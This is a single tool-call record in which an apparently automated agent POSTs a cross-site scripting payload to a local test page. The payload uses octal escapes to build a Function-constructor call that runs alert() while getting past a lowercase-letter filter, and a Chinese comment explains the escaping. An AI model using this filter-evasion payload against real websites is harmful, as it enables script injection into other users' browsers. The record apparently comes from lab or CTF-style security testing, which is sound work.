# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"fill 与 constructor 字面含被禁小写字母，全部改为八进制转义：\\\\146\\\\151\\\\154\\\\154 (fill) 与 \\\\143\\\\157\\\\156\\\\163\\\\164\\\\162\\\\165\\\\143\\\\164\\\\157\\\\162 (constructor)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"\";[]['\\146\\151\\154\\154']['\\143\\157\\156\\163\\164\\162\\165\\143\\164\\157\\162']('\\141\\154\\145\\162\\164(`X\\123S`)')()//"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32775/page"},"identifier":"post_xss_octal_full"}
```

